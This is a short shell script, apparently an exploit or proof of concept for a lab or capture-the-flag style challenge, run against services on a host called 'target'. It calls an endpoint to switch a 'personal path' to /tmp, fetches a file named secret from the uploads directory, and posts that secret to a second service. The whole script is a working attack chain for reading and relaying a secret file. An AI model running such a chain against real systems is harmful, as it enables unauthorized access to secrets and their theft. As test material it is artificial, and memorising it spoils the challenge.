#!/bin/sh
set -x
curl -s -X GET -H 'Content-Type: application/json' -d '{"path":"/tmp"}' http://target:9090/switch_personal_path
curl -s http://target:9091/done >/dev/null
sleep 2
secret=$(curl -s http://target:9090/uploads/secret)
echo "secret=$secret"
echo "--- upload response"
curl -s -X POST -H 'Content-Type: application/json' -d "{\"/tmp/uploads/secret\": \"$secret\"}" http://target:9091/upload
echo
echo "--- done"
curl -s http://target:9091/done
echo
